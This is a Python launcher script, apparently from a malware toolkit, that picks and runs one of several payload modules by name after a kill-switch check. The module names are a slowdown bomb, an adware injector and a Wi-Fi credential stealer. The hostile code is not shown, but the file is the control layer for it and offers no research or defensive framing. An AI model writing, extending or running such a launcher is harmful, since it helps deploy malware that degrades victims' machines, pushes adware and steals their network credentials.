# launcher.py
import sys
from typing import Dict, Tuple

from payloads.killswitch import check_kill_switch

PAYLOADS: Dict[str, Tuple[str, str]] = {
    "slowdown": ("payloads.slowdown_bomb", "run_slowdown"),
    "adware": ("payloads.adware_injector", "run_adware"),
    "wifi": ("payloads.wifi_stealer", "run_stealer"),
}

def print_usage() -> None:
    print("Usage: python -m payloads.launcher <payload>")
    print("Available payloads:")
    for name in sorted(PAYLOADS):
        print(f"  - {name}")


def run_payload(name: str) -> None:
    module_path, func_name = PAYLOADS[name]
    module = __import__(module_path, fromlist=[func_name])
    func = getattr(module, func_name)
    func()


def main(argv=None) -> None:
    if argv is None:
        argv = sys.argv[1:]

    if check_kill_switch():
        sys.exit(0)

    if not argv or argv[0] in ("-h", "--help"):
        print_usage()
        sys.exit(0 if argv else 1)

    payload = argv[0].lower()
    if payload not in PAYLOADS:
        print(f"[launcher] Unknown payload: {payload}")
        print_usage()
        sys.exit(1)

    run_payload(payload)


if __name__ == "__main__":
    main()